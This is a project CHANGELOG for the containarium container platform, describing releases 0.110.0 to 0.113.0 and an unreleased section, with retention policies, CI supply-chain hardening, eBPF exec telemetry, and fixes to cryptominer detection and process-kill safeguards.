- **Per-class retention policy and per-organization legal holds, stored and settable, with nothing enforced yet** (#2875, slice A of #2576). A new admin-only `RetentionService` (`GET`/`PUT /v1/retention/policy`, `GET /v1/retention/holds`, `PUT`/`DELETE /v1/retention/holds/{org_id}`) keeps a retention window for each of five data classes (prompts, responses, gateway logs, session transcripts, evidence bundles) and a legal hold per organization. A class nobody has set reports its default (30 days for prompts and responses, 90 for gateway logs and session transcripts, 365 for evidence bundles). The CLI is `containarium retention policy get|set` and `containarium retention hold list|set|release`. Every change writes an audit entry (`retention.policy.set`, `retention.hold.set`, `retention.hold.release`) while the change is still pending, so a failed audit write changes nothing. With Postgres configured the three new tables `retention_policy`, `retention_windows` and `retention_legal_holds` back it; without Postgres the daemon uses an in-memory store, and with Postgres configured but the store failed to install the service answers `UNAVAILABLE` instead of falling back to memory. **Nothing is swept or deleted yet:** the dry-run report (#2876), enforcement (#2877) and the audit-log purge (#2878) are separate work. See `docs/security/DATA-FLOW-AND-RETENTION.md`.

### Fixed

- **`run_agent_skill` (MCP) and `containarium agent run` print the run id and the server's status message** (#2919). Both printed the box, git commit and artifact, but never the response's `run_id`, and with no artifact they fell back to a stale "the in-box agent loop is a Phase 0 seam" line. Against a control plane that runs skills asynchronously (it returns a run id and a status message, no artifact yet) the caller got no handle to follow the run, and a failed run looked the same as one still running. Both now print `Run: <run_id>` whenever one is returned, print the server's message as `Message:` when present, and, with a run id but no artifact, say how to follow it (`crew_logs` / `containarium crew logs <run-id>`). With neither, they print `(no artifact returned)`. `RunAgentSkillResponse` gains an optional `message` field (6) for that server status; this daemon leaves it empty, so its responses are unchanged.
- **`CreateContainer` and `containarium create --stack` reject an unknown stack ID with `InvalidArgument`** (#2860). The error names the bad ID and lists the valid stacks, and it is returned before any allocation or placement. `container.Manager.Create` returns the same error for callers that bypass the RPC. An unknown ID used to be accepted and the box was still created.
- **A successful `InstallStack` of a dev stack is recorded as the box's stack, so `list` and `get` report it** (#2859). The latest successful install replaces the stored value, because the model holds one stack per box. A failed install records nothing, and base scripts, including the startup timezone reconcile that runs in every running box, never overwrite it. A failure to write the key after a successful install is logged, not returned.

### Internal

- **`go vet -tags containarium_client ./...` passes on `main`, and the Windows build is checked over the whole tree, not just the client** (#2864, #2886). 32 `internal/server` files (11 source, 21 test) used a `!containarium_client` symbol (the Postgres-backed stores in `internal/auth` and `internal/cluster`) without that constraint, directly or through a file that did, so the package and every test that imports it, including `internal/client`'s, failed to compile under the tag. They now carry `//go:build !containarium_client`. Nothing shipped changes: the client binary never imports `internal/server`, and the daemon's package and file lists are identical; its binary matches a build of `main` with the same two-line shift in those files. `GOOS=windows go build ./...` stays unsupported as written, because the daemon side imports `internal/agentbox` (Unix-only by design) or `internal/netbpf` (Linux eBPF); the new `scripts/test-build-constraint-sets.sh` builds every other package for Windows against an explicit exclusion list, and fails on a stale entry. `cli-split-gates` runs it; `docs/RELEASE-PROCESS.md` names the supported invocations.

### Security

- **The `workflow-lint` lane now runs zizmor and fails on `pull_request_target`, template injection and over-broad `permissions`** (#2904, follow-up to #2793). zizmor 1.31.1 is installed from its release tarball with a pinned sha256, and `scripts/ci/check-workflow-security.sh` fails the lane on those three rules (the other zizmor audits are not enforced). Its self-test runs one seeded bad workflow per rule from `scripts/ci/testdata/zizmor/` and must see each rejected and a good one accepted. On the current tree the new rules found real violations, fixed without changing what the workflows do: `${{ inputs.version }}`, `github.event_name`, `secrets.GITHUB_TOKEN`, `github.actor` and a step output are passed to `run:` through `env:` instead of being spliced into the script, and write scopes (`packages`, `security-events`, `id-token`, `contents: write`) moved from workflow level to the jobs that use them. Of the shellcheck codes ignored in #2865, the ones that were trivial are fixed (quoted `$GITHUB_OUTPUT` and a nested `$VERSION_CODENAME`, `for _` for unused loop counters), and the six kept (SC2015, 2024, 2046, 2086, 2129, 2209) each have a one-line reason in `.github/actionlint.yaml`. The action allow-list inventory is recorded in `docs/security/ACTION-ALLOW-LIST.md`.
- **Node 20 (end of life, with no fix for the October Node security release) is replaced by Node 22** (#2918). `web-ui/Dockerfile` now builds and runs on `node:22.23.4-alpine`, and the `agent-runtime`, `licenses`, `proxyproto-e2e` and `release` workflows use Node 22. The Go 1.26.10 pins for GO-2026-6809 had already landed in #2871.

### Fixed

- **`podman_enabled` now reports whether the box was created with Podman** (#2858). Create records `user.containarium.podman_enabled` (`true` or `false`) and list/get read it back; the REST client now decodes the field under its real name (`podmanEnabled`; it read a stale `dockerEnabled` tag and so never saw it). Boxes created before this release have no stored value and keep reporting `true`, which is wrong for any of them created with `enable_podman=false`; peer backends on an older version also report `true`. Kubernetes boxes report `true` (no toggle). This supersedes the 0.110.0 note that `PodmanEnabled` is `true` for every box because Podman is in every image: it is not, since `enable_podman` decides whether Podman is installed, nesting and the baked image.

## [0.113.0] - 2026-10-22

### Added

- **`containarium box delete <username> --yes [--force]`**, the noun-verb form of `delete`. It refuses without `--yes`, because deleting a box removes the container and its disk; the box must be stopped unless `--force`. It shares one code path with `containarium delete`, which is unchanged (it still has no `--yes`, so existing scripts keep working). The cloud side got the matching `cloud-cli box delete --yes`.
- **Managed-cluster autoscaler scale-down timers can be overridden for test lanes, and the release-gating KVM e2e uses that to stop waiting ~12 minutes per tag.** Two daemon env vars, `CONTAINARIUM_CLUSTER_CA_SCALE_DOWN_DELAY_AFTER_ADD` and `CONTAINARIUM_CLUSTER_CA_SCALE_DOWN_UNNEEDED_TIME` (Go durations), are rendered into the cluster-autoscaler unit as `--scale-down-delay-after-add` / `--scale-down-unneeded-time`. Unset, the unit is byte-for-byte what it was: stock CA, 10m each, which is what production runs. A malformed or non-positive value is logged and ignored. The KVM lane sets `5m` / `1m` on tag runs only, which cut the lane from 22.2m to 14.1m in a rehearsal (the scale-down step from 11m43s to 3m43s). The lane script fails if timers were requested but the daemon never logged applying them, so a silent fall back to the stock timers cannot just make the gate slow again. Nightly runs keep the stock timers, so the default cadence is still exercised. Both values can be tuned through repository variables of the same names.

### Changed

- **The exec watcher no longer reads `/proc/<pid>/stat` for every exec** (#2893, follow-up to #2765). The kill's pid-reuse check needed the matched process's start time, so #2765 read it on the ring consumer for every decoded exec, although only an exec that is killed ever uses it. Under an exec flood that per-exec read slows the consumer, and a slow consumer loses events (`exec-events-lost`). The watcher now stamps each exec with the boot clock (`CLOCK_BOOTTIME`, in the same clock ticks as field 22) when it decodes it. The kill reads the pinned pid's start time once and refuses a process that started after the stamp as `pid reused`. The matched process forked before it exec'd, so it always passes. The residual exec-to-decode window (at most one 50 ms drain) is the same as before. No stamp, or a stat that cannot be read, is refused as `START_TIME_UNKNOWN` (fail closed); a failed clock read is counted and logged (first, then every 1,000th). An exec whose process exited before it was decoded used to be skipped as `START_TIME_UNKNOWN`; it is now stamped like any other and its kill is skipped as `PROCESS_GONE` (or `PID_REUSED` if a newer process holds the pid). `BenchmarkExecCapture` measures the per-exec cost on Linux, and the eBPF lane runs it. On the lane's 4-vCPU runner, the stat read cost ~14 µs per exec, about 4x the rest of the consumer's per-exec work (~3.6 µs). The stamp costs ~0.39 µs. At 20,000 execs/s that is ~28 % of one core for the read, against ~0.8 % for the stamp. Enum values and the audit format are unchanged; the `kill` row's `start_time` is now the exec's stamp.

### Fixed

- **Miner-signature argv markers match where a real argument begins, and `kill_process` refuses up front on a non-Incus runtime** (#2768, parts 4 and 1). The rule now gets the real NUL-separated argument vector instead of the space-joined line, so a marker that only appears inside an argument is not a match: `git commit -m "document stratum+tcp:// pool format"` no longer raises a HIGH finding (or, with `kill_process`, kills the git). A literal marker must begin an argument, or the value of an option argument `--opt=value` (so `--url=stratum+tcp://...` still matches), and a space in a marker is an argument boundary (`--coin ` is the argument `--coin` followed by another). Glob markers match consecutive whole arguments. An argument that begins with a marker still matches whatever the command: `grep -r --donate-level docs/` raises the finding, a documented limitation with no command allowlist. On a container whose init has no Incus payload cgroup, the kill used to fail its cgroup compare and was audited as a misleading `pid reused`; it is now refused before any pid is pinned, with the new `KillSkipReason` `RUNTIME_UNSUPPORTED` (7) and the audit reason `kill_process is Incus-only`. The sentry guide and the process-guardrail design doc say so. Finding evidence and the exec stream still show the joined command line.

- **The miner-signature exec hasher pins the pid, caches hashes, and reports its drops** (#2768, parts 2 and 3). It used to read `/proc/<pid>/exe` with no check that the pid still belonged to the exec's process, so a pid reused while the request waited got another binary's hash attributed to the original exec's finding. It now opens `exe` first, then reads the pid's `/proc/<pid>/stat` start time and skips the event if that process started after the exec's decode stamp, the check the kill applies (#2765, #2893). An exec with no stamp is skipped too. Hashes are cached by the executable's (device, inode, size, mtime, ctime), at most 4096 entries, so a busy host no longer re-reads the same `/bin/sh` for every exec and fills the 64-deep queue. Drops on a full queue were a sparse log line; they are now the new `GetSentryStatus.exec_hashes_dropped` and `exec-hashes-dropped: N` in `containarium security sentry status`.

- **Threat-detection cleanups from the #2759 review** (#2768, part 5). The process responder resolves a finding's effective policy once and uses that one read for both the kill and the policy action. It used to read it twice, so a policy store that failed between the two reads could leave a killed process without its throttle or freeze. `containarium security findings list` and `resolve` now decode the gateway response into the generated protobuf types instead of a hand-mirrored struct with string enums. `--json` prints that protojson, which leaves out empty fields where the old output printed them as `""` or `null`. `miner-signatures add/remove --kind` takes its allowed values from the `MinerSignatureKind` enum instead of a hand-kept map. The miner-signature RPCs validate a pattern once: every refusal from `NormalizeMinerSignature`, and so from `AddSignature` and `RemoveSignature`, wraps the new `threatdetect.ErrMinerSignatureInvalid`, which the server maps to `InvalidArgument`.

- **Process guardrail: a shared finding is resolved when the last box holding it ends, and a deleted box no longer holds a finding open** (#2835, follow-ups to #2831). When an operator released box A of a shared miner-signature finding and box B still held it, the finding stayed open; if B's action then ended by its TTL, by the orphan sweep or by B being deleted, nothing resolved it. Now the write that records B's end also resolves the finding, as one post with finding `state: 2` carrying B's record, provided the operator's release is still the latest action on A (an A throttled again after its release no longer counts). With no standing operator release, an expiry or deletion leaves the finding open, as a single box's expiry always has. Every Incus delete the daemon makes (the delete RPC and TTL sweeper, the cloud actuator, sandboxes) now closes the deleted box's open action in the background, without undoing anything on the box and without failing the delete (the delete makes one extra Incus lookup first, to learn the instance id; the close's store and Incus work is limited to 10 s, not counting its wait for the responder's lock), with the new `released_by` value `container-deleted`. When the deleted instance's id or the action's id is unknown, the close looks the box up and closes the action only if no box by that name exists, so a new box that took the name keeps its action and its undo, so the finding no longer shows the deleted box's `APPLIED` record. Action rows now record the Incus instance id (`volatile.uuid`, new `security_actions.instance_id` column, added in place): before undoing, the TTL sweep, the orphan sweep and an operator release look the box up, and a box that is missing or was re-created under the same name has its action closed the same way, so the old box's saved CPU limits are never written onto a new box; a not-found from the undo alone is confirmed by a fresh lookup before the action is closed. An apply that was recorded but never confirmed on another box (the daemon died mid-apply) still holds the finding open until the orphan sweep ends it, at most about 6 minutes, but is no longer shown as `APPLIED`. A response stored by a daemon from before per-box records (no `container`) is no longer relabelled as the next killing box's: when an action stands, the kill rides on that box's `APPLIED` record. Webhook posts: a plain resolve (`findings resolve`, or the responder's cleanup after a kept-open release) now names the box of the response it carries in its top-level `container`, and the in-memory store's re-fire posts name the box that re-fired, as the Postgres store's already did. The sentry guide now says exactly which posts' `container` equals `response.container` (all that carry a response except those caused by a re-fire). The `ResolveWithResponse` interface doc no longer claims that an error means nothing was written. `released_by` is a string; the proto comment now lists its values.

- Fix concurrent access to in-memory security findings and preserve concurrent updates when audit logging fails (#2767).

### Documentation

- **The sentry guide and process-guardrail design now describe the shipped `kill_process` and hasher checks** (follow-up to #2765, #2867, #2894, #2906). `docs/THREAT-DETECTION-SENTRY-GUIDE.md` no longer calls the same-box pid-reuse start-time check "a follow-up (#2765)": the kill pins the pid with a pidfd, re-checks its cgroup, then compares the pinned process's `/proc/<pid>/stat` start time with the exec's decode stamp (`startedAfterStamp`), and a reuse is skipped as `PID_REUSED`; only a reuse inside the exec-to-decode window (at most one 50 ms drain) is not excluded. The `argv` row of the matcher table now says markers match the real argument vector where an argument begins, not a substring of the joined line. `docs/architecture/process-exec-guardrail.md` gets the same kill-path wording (`PID_REUSED`, `START_TIME_UNKNOWN`, `RUNTIME_UNSUPPORTED`), the argv rule, and the hasher's pid pin, file-identity cache and drop counter.

### Internal

- **Every CI Go setup now saves its cache from `main` only, and the CLI lane no longer re-runs tests the full-tree job already runs.** The remaining 30 `actions/setup-go` uses (everything outside the five heavy jobs moved in 0.112.0) still used setup-go's built-in cache, which saves a PR-scoped entry on every PR. No other PR can read those entries, and they kept the repo's Actions cache over its 10 GB limit (12.74 GB on 2026-10-21), where eviction threatens `main`'s caches. They now use `.github/actions/setup-go-cached` with one shared `cache-name: shared`: saved from `main` once a day by the first job to finish, restored read-only everywhere else. `cli-split-gates` drops its default-tags `go test` step (~4 minutes per PR). `proxyproto-e2e`'s required "Unit + default e2e" job already runs those same seven packages, with the same default tags and `-race`, as part of the whole module. The client-tag run, which nothing else covers, stays.

- **A release-cut PR no longer runs the full suite.** A cut changes only `CHANGELOG.md` and the `Version` constant, yet it ran every heavy job twice (PR, then push to `main`), ~10–14 minutes on the release's critical path. Now each heavy workflow (`golangci-lint`, `proxyproto-e2e`, `cli-split-gates`, gosec in `security`) first runs a `Release-only diff?` job, `.github/actions/release-only-diff`. It answers true only when three things hold: the event is a PR into `main` or a single-commit push to it; `scripts/ci/release-only-diff.sh` finds nothing but those two changes; and the base commit already passed the same workflow on `main`. When it does, the heavy jobs skip, which branch protection counts as passing. gosec instead re-uploads the base commit's stored analysis, because its required check only exists once a SARIF is uploaded. The answer is false on any doubt, and the jobs are gated with `!cancelled()`, so a failing detector runs the suite rather than skipping it. govulncheck and Trivy still run because their databases change independently of the code. The detector's `--self-test` runs in the `workflow-lint` lane.

## [0.112.0] - 2026-10-21

### Added

- **`containarium info` and MCP `get_system_info` show each storage pool's fill** (#2823, part B2). The CLI prints a "Storage Pools" block that flags `WARNING` (85 % or more) and `CRITICAL` (95 % or more) pools, and the MCP tool lists each pool with its fill and level. Both read `SystemInfo.storage_pools` through the generated contract: gRPC directly, and the HTTP client and MCP through grpc-gateway JSON, decoded with protojson. `incus.ServerInfo` gains `StoragePools`, and the pool level type moves to `pkg/core/incus` (`StoragePoolLevel`) so the client side can carry it. `internal/poolcapacity` keeps aliases of the same names.

### Fixed

- **Process guardrail: a shared finding is resolved when the last box holding it ends, and a deleted box no longer holds a finding open** (#2835, follow-ups to #2831). When an operator released box A of a shared miner-signature finding and box B still held it, the finding stayed open; if B's action then ended by its TTL, by the orphan sweep or by B being deleted, nothing resolved it. Now the write that records B's end also resolves the finding, as one post with finding `state: 2` carrying B's record. With no operator release on any box, an expiry or deletion still leaves the finding open, as a single box's expiry always has. Deleting a box (`DeleteContainer`, including the TTL sweeper's deletes) closes its open action without calling Incus, with the new `released_by` value `container-deleted`, so the finding no longer shows the deleted box's `APPLIED` record. A box removed some other way is closed the same way by the next TTL or orphan sweep, which now treats Incus "not found" as gone instead of retrying the undo every minute. An apply that was recorded but never confirmed on another box (the daemon died mid-apply) still holds the finding open until the orphan sweep ends it, at most about 6 minutes, but is no longer shown as `APPLIED`. A response stored by a daemon from before per-box records (no `container`) is no longer relabelled as the next killing box's: when an action stands, the kill rides on that box's `APPLIED` record. Webhook posts: a plain resolve (`findings resolve`, or the responder's cleanup after a kept-open release) now names the box of the response it carries in its top-level `container`, and the in-memory store's re-fire posts name the box that re-fired, as the Postgres store's already did. The sentry guide now says exactly which posts' `container` equals `response.container` (all that carry a response except those caused by a re-fire). The `ResolveWithResponse` interface doc no longer claims that an error means nothing was written. No migration; `released_by` is a string, and the proto comment now lists its values.
- **The in-box malware scan can now read root-only files** (#2888). `clamscan` pre-checks each file with `access(2)`, which the kernel evaluates with the real uid and, for a non-root real uid, without effective capabilities, so the scan (real uid `nobody`, holding `CAP_DAC_READ_SEARCH`) reported "Access denied" on `/root`, the logs and every other root-only file and always ended `incomplete (clamscan exit 2)`. The scanner now runs with real uid 0, effective uid and gid 65534, a bounding/inheritable/ambient set pruned to `dac_read_search` only, and `no_new_privs`. Residual risk (a compromised scanner can `setuid(0)` back, holding that one capability) is documented in `docs/security/TENANT-MALWARE-SCAN.md`. Found on the first real run on a real box.

### Documentation

- **Sentinel secret rotation and convergence runbook** (#1365): `docs/SENTINEL-AUTH-SECRET-ROTATION-RUNBOOK.md` covers the AUTH and ADMIN secrets, what degrades during the mismatch window, a zero-sentinel-to-daemon-window path via the ed25519 dual-accept verifier, verification, rollback, and the Terraform boot-time rewrite hazard.

### Internal

- **Release builds no longer compile every binary twice, and the heavy CI jobs get a Go build cache that actually holds their own work.** `release.yml`'s `build-bundle` reran `make build-release` (plus buf and the eBPF compile) after `build-and-release` had already built the same binaries. That was ~8 minutes on the critical path of every tag. It now downloads the three `linux-amd64` binaries `build-and-release` attached to the Release, so the air-gapped bundle ships byte-identical copies of the checksummed files. A new composite action, `.github/actions/setup-go-cached`, replaces `actions/setup-go`'s built-in cache in the five heavy compile jobs: the release build, the release-artifact gate, the CLI build and test jobs, and the full-tree `-race` run. The built-in cache shared one key per `go.sum` across every job, so each job restored whichever job had saved first, and that cache never refreshed. It also saved PR-scoped entries no other PR can read, which kept the repo over its 10 GB cache limit and evicted main's. The new cache is scoped per job, saved only from `main`, refreshed daily, and restored read-only everywhere else. Cached test results are invalidated after restore, so only compilation is reused.

## [0.111.0] - 2026-10-21

### Added

- **Per-pool storage capacity in `SystemInfo`, with the storage-pool alerts covering peer backends** (#2823, part B1). `SystemInfo` gains `storage_pools`, a list of `StoragePoolCapacity` entries (`pool`, the typed `driver`, `used_bytes`, `total_bytes`, a `StoragePoolCapacityLevel` enum of `OK`, `WARNING` (85 % or more) or `CRITICAL` (95 % or more), and `observed_at`). The daemon fills it from the pool capacity monitor's last snapshot, so `GetSystemInfo` makes no extra Incus call. The metrics host reads each peer's pools from the forwarded `GetSystemInfo` and records `storage_pool_used_bytes` and `storage_pool_total_bytes` under the peer's `backend_id`, so the `storage_pool_alerts` rules now fire for peer backends as well. Previously a peer reported only its summed disk. That forwarded response is now decoded with protojson against the contract instead of a hand-written struct. The `containarium info` block and the MCP `get_system_info` lines follow in part B2. Not verified: the 95 %-is-about-92 %-of-zpool reading (taken from the Incus ZFS driver), a run against a real Incus host, and the series names in a live VictoriaMetrics.

### Security

- **Every GitHub Action is pinned to a full commit SHA, and a `workflow-lint` lane keeps it that way** (#2793). All 157 floating `uses:` references (tags and the `@master` / `@release/v1` branches) now carry the commit they resolved to, with the old ref as a trailing comment so Dependabot still bumps them. Branch pins (`trivy-action`, `gosec`, `gh-action-pypi-publish`) are frozen at the branch head on the pinning day. The new workflow runs a checksum-verified `actionlint` and `scripts/ci/check-action-pins.sh`, which has a self-test proving it rejects tag and branch pins. Open Dependabot action PRs need a rebase.

### Fixed

- **The ClamAV install and scan no longer fail on a box that does not have ClamAV yet** (follow-up to #2658/#2659). The "is ClamAV installed?" check ran a bare `command -v clamscan`; on Debian and Ubuntu `sh` is dash, which exits 127 for a missing command, and Incus reports an exec exit status of 127 as an error, so `clamav install` answered `FAILED: could not reach the box` and a scan came back `incomplete` instead of `not_installed`. The probes now pin the exit status to 0 or 1 (`presenceProbe`), also for the Debian-family check, which had the same problem on non-Debian boxes. A new test runs the real `/bin/sh` on the probe strings. Found by the first run of the feature on a real box.
- **Go toolchain 1.26.10** (GO-2026-6809, `crypto/x509`). `go.mod`, every CI workflow and the image builds moved from 1.26.9; the `govulncheck` gate had started failing on the standard library advisory, which blocked every PR. No code change.
- **Process guardrail: the in-memory and Postgres finding stores now keep a kill on record the same way, and a stale kill no longer rolls the count back** (#2816, follow-ups to #2789). When a finding had a kill on record and a later write carried no kill but a skip reason, the in-memory store kept the stored skip reason (or none) and Postgres kept the writer's reason. Both now keep the stored kill whole: `process_killed`, the latest `killed_pid`, `kills` and the skip reason. A write that carries a kill with a lower `kills` count than the one on record now keeps the stored kill too, in both stores. Before, a release, TTL expiry or orphan sweep that could not read the finding fell back to its action row's first pid with a count of 1, and that overwrote the newer pid and count. One test runs the same write sequences against both stores and checks the stored, re-read and delivered kill facts. It covers the Postgres rule that keeps a write's own, newer kill, which no test covered before. The orphan sweep now has a test showing it keeps a refused kill's skip reason, as release and expiry already did. The webhook bound for a respawning miner is now tested with kills and skipped kills mixed. The measured result is 60 or 61 posts an hour for a miner that respawns every second, with or without an occasional skipped kill: the first kill and the first skip at once, then at most one a minute. This matches the "about one post a minute" in the 0.110.0 entries. The 117 to 119 an hour from the #2789 review came from the gate before its final fix and does not happen on main. The sentry guide now states this bound.
- **`kill_process` no longer signals a pid reused by another process inside the same box** (#2765). The host-side miner kill pinned the pid with a pidfd and re-checked its cgroup, which stopped reuse on the host or in another box but not inside the same box between the exec and the pin. The exec watcher now reads the process's start time (`/proc/<pid>/stat` field 22, clock ticks since boot, parsed from the last `)` so a crafted comm cannot shift it) when it decodes the exec, and the kill compares it with the pinned process's start time right before the signal: a mismatch is skipped as `pid reused`, audited as `kill-skipped` with both start times. An exec whose process had already exited when it was decoded has no start time and is never signalled: new `KillSkipReason` `KILL_SKIP_REASON_START_TIME_UNKNOWN` (6). The `kill` audit row now also names the start time.
- **The daemon no longer blocks for minutes at start when core Postgres is down** (#2824). Every Postgres-backed store retried its own connection five times, 3 s apart, one store after another, with no deadline on the ping, before the daemon opened a listener: about 5 minutes of a dark API, long enough to fail a health-gated deploy and its rollback. One startup check now gates them all: it pings Postgres for up to `CONTAINARIUM_STARTUP_POSTGRES_TIMEOUT` (default `20s`). If that fails, every database-backed store is skipped at once, the daemon serves, and it reports DEGRADED: one log line, readiness entry `containarium.core_postgres` `NOT_SERVING` at `GET /v1/health?service=containarium.core_postgres`, and a `core Postgres` line in `containarium doctor`. Each connection attempt (`connectToPostgres`, the app and traffic stores) now has a 5 s ping deadline. Degraded semantics are unchanged: skipped APIs stay unregistered, no audit store means no sentry and no unpersisted audit writes, and the secrets REQUIRE_ENVELOPE/KMS gate is untouched. Restart the daemon once Postgres is back to re-enable those stores. The operator runbook has the details.

## [0.110.0] - 2026-10-20

### Upgrading

- **Sentinel SSH enforce mode (`ssh-authz-plugin --ssh-authz-enforce`, Terraform `ssh_authz_enforce`) is still off by default; read this before turning it on** (#2815). Upgrade the sentinel binary to this release first: an older binary enforces without routing offers itself and keeps the multi-credential gap. Enforce mode now reads `--sshpiper-config` (default `/etc/sshpiper/config.yaml`, the file the yaml plugin reads; the plugin refuses every login if that file holds a field its router does not model). Right after a sentinel manager restart every login is "unknown" until each healthy backend has synced its keys, and enforce mode refuses unknown logins (logged as `routing not ready, keystore not yet synced`), so expect a short window of refused logins on restart. Run the `ssh-session-plugin` from this release too: it now skips connections the authz plugin routed, so an older one would record the same session twice. The audit-only default needs no action, with one exception: `ssh-authz-plugin` now offers `publickey` only in both modes and refuses password, keyboard-interactive and `none` attempts itself, so a sentinel that relied on another method reaching yaml will stop accepting it.
- **`containarium ssh rotate` and the post-login key check need a server that implements the SSH key challenge endpoint** (#2536). The command calls `POST /v1/user/ssh-keys:challenge` and registers the new key with the signed proof; this repository's daemon does not serve `/v1/user/ssh-keys`, so against it `ssh rotate` stops with "SSH key rotation is not supported" and leaves the existing SSH config and key untouched, and the post-login check silently skips. Nothing else changes for clients that do not run `ssh rotate`.
- **Existing skill boxes keep the old credential-expiry alert policy until their agent runtime is reinstalled** (#2833). Update the daemon first, then follow "Upgrading existing skill boxes" in `docs/ALERTING-SETUP.md` for each reused box. Skipping it causes no outage; the timestamp-based alert simply continues without authentication-failure evidence.
- **Helm: no action for existing releases** (#2776). `gateway.createNamespace` defaults to `true`, so the chart renders the same gateway Namespace as earlier releases. Do not flip an existing release to `false`: Helm deletes the namespace and its Secrets on upgrade.

### Added

- **Published Helm charts get an install/upgrade test** (#2574). CI installs chart `0.108.0`, upgrades to the target release and clean-installs it from GHCR in a disposable Kubernetes 1.31.0 kind cluster, checking the daemon's pulled image and readiness. PRs also exercise their own packaged chart. The release workflow runs the same check after publishing each tagged chart; EKS/GKE provider coverage remains unverified.
- **Release signatures are verified after upload** (#2561). The release job downloads its published Sigstore bundles and checks every asset's signature, required artifacts, SPDX SBOMs, checksums and chart metadata. A read-only workflow can repeat the verification for an existing RC. Consumer instructions preserve the exact case-sensitive repository identity.
- **Proof Pack: a repository's tests, run by the platform in a box, with outcomes and logs recorded** (#2797, slice 1 of #2366). New message-only `proto/containarium/v1/proof_pack.proto` (`ProofPack`, `ProofStep`, `ProofKindCount`; enums `ProofPartKind`, `ProofCommandSource`, `ProofPackStatus`) and `internal/proofpack.Generate`. Generate reads the `test:` key of the repository's `.github/containarium.yml`: one command, or a list of `{name, kind, run}` steps with kind `unit|integration|e2e|static_analysis|security_scan|test`. It falls back to `make test` when the repository has a Makefile, and otherwise records `NO_COMMANDS`. It runs each step in the box through the Incus exec backend, under a per-step timeout. For each step it keeps the last 256 KiB of combined output (bounded in the box), the exit status, the duration and the SHA-256 of the stored log. The command lines and the environment are never recorded; a step is identified by its declared name and kind. `containariumd proof-pack generate <container> [--dir] [--step-timeout] [--out]` is a server-side command over the same function: it writes the pack as JSON and exits 1 unless the status is `PASSED`. The coding agent's `tests_run` is not an input. Sealing the pack and attaching it to a PR are #2798, and the crew's independent test-execution role is #2799. Format and rules: `docs/PROOF-PACK.md`.
- **CI now checks the licences of the web UI and `agent-runtime` npm dependencies, and the web UI ships its packages' notices** (#2754). `scripts/ci/npm-licenses.sh check` installs each project's production dependencies in a scratch copy and applies the Go check's allow-list. The web UI's bundle carried none of its ~177 packages' copyright notices; `web-ui/THIRD-PARTY-LICENSES.txt` now supplies them and `build-webui.sh` embeds it. Three exceptions are recorded with reasons in `docs/security/DEPENDENCY-LICENSES.md`, including `@anthropic-ai/claude-agent-sdk` (Anthropic's commercial terms, installed by the customer's box, not redistributed by us).
- **`NOTICE` carries the attribution notices Apache-2.0 §4(d) requires** (#2561). `scripts/ci/notice.sh generate` collects the NOTICE text of every Go module linked into a shipped program (13 today) plus the vendored Kubernetes protos, and the `licenses` workflow now fails when a new dependency brings a NOTICE the file lacks. Each release attaches `NOTICE` and `LICENSE`, so a binary downloaded alone has them beside it. The web UI's npm packages are attributed in `web-ui/THIRD-PARTY-LICENSES.txt`.
- **Every release file is signed with keyless cosign** (#2561). A new `sign-release` job in `release.yml` runs after the binaries, the air-gapped bundle and the Helm chart are uploaded, signs every file on the Release through GitHub OIDC (no project key), verifies each signature against the workflow's own identity, and attaches `<file>.sigstore.json` beside it. `docs/security/VERIFYING-RELEASES.md` has the `cosign verify-blob` command. It runs on tag pushes only, so a rehearsal does not write to the public transparency log; the first release after this lands is its first real run.
- **Host-side eBPF exec telemetry: the kernel program, build and loader** (#2637, part of #2711; design `docs/architecture/process-exec-guardrail.md` component 1). A second BPF object, `execwatch.bpf.o`, attaches one program to the `sched/sched_process_exec` tracepoint, filters in-kernel by walking the task's cgroup ancestors against a `watched_cgroups` map the daemon fills from each running container's cgroup id, and emits a fixed-layout record (`host_pid, ppid, uid, cgroup_id, comm, filename, argv[512], argv_truncated`) to a 1 MiB ring buffer; argv is read from `mm->arg_start..arg_end` with CO-RE, capped at 512 bytes, and the environment is never read; ring overflow is counted, never blocks an exec. `make build-bpf` now generates `vmlinux.h` from the build host's kernel BTF with `bpftool` (gitignored, never checked in) and compiles both objects, failing with a message naming the missing piece when `bpftool` or `/sys/kernel/btf/vmlinux` is absent; the `embed_bpf` tag embeds both. `internal/netbpf` gains `LoadExecWatch`/`ResolveExecWatch` (same `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` value: `embedded`, or the sibling `execwatch.bpf.o` of a netpolicy object path), `WatchCgroup`/`UnwatchCgroup`, `ConsumeExecEvents` and `ParseExecEvent` (wire layout pinned by test). The `ebpf-load.yml` lane proves the object on a real kernel: loads, one event for an exec in a watched cgroup and none for a host exec, a 10k-exec burst reports a lost count (10,000 undrained execs → 1,272 kept, 8,729 counted), and the per-exec overhead is measured: at 983 execs/s for 60 s, 0 events lost, kernel-side 1.21 % + ring consumer 1.74 % = 2.95 % of one core, i.e. 0.37 % of the 8-core runner's CPU — accepted against the bar "< 1 % of host CPU at 1,000 execs/s" (decided 2026-10-19; a follow-up tracks bringing the Go consumer under 1 % of a core). Kernel floor for this object only: 5.8 (ring buffer), 5.6 (`bpf_get_current_ancestor_cgroup_id`) and kernel BTF; the network object keeps 5.4. The daemon wiring, `StreamExecEvents` RPC, `containarium security exec-events` and the `exec-telemetry` status line follow in the second part of #2637.
- **`containarium security exec-events` and the exec-telemetry wiring** (#2637 part B, part of #2711). The daemon's `ExecWatcher` loads `execwatch.bpf.o` when the network-policy enforcer starts, keeps the kernel's `watched_cgroups` map in step with the running tenant containers on the enforcer's 10 s reconcile (init pid → `/proc/<pid>/cgroup` → `/sys/fs/cgroup/<path>` inode; core-role containers are never watched; a restarted box swaps its id), attributes each ring event to its container and hands it to rules implementing the new optional `threatdetect.ExecConsumer` interface (same panic recovery as `CPUConsumer`; no rule consumes them yet — the miner-signature rule is #2638) and to a bounded fan-out for the new server-streaming `StreamExecEvents` RPC (`GET /v1/security/exec-events`; `since` replays a bounded in-memory ring of recent events, `follow` keeps the stream open; a subscriber that falls behind is dropped with RESOURCE_EXHAUSTED, the kernel ring consumer never waits). Events are not written to the audit log. `containarium security exec-events [--container] [--since] [--follow] [--json]` prints one line per exec. `GetSentryStatusResponse` gains `exec_telemetry` (`ok` or `unavailable (<reason>)`) and `exec_events_lost`; `security sentry status` prints `exec-telemetry: …` and `exec-events-lost: N`; `Evidence` gains `execs` (`ExecEvidence`). When the second object cannot be loaded or attached (no BTF, verifier rejection, object not built) the status says `exec-telemetry: unavailable (<reason>)`, the flow rules keep running, and the sentry-health loop raises the `SENTRY_UNAVAILABLE` finding with the stable subject `exec-telemetry unavailable`. `incus.ContainerInfo` 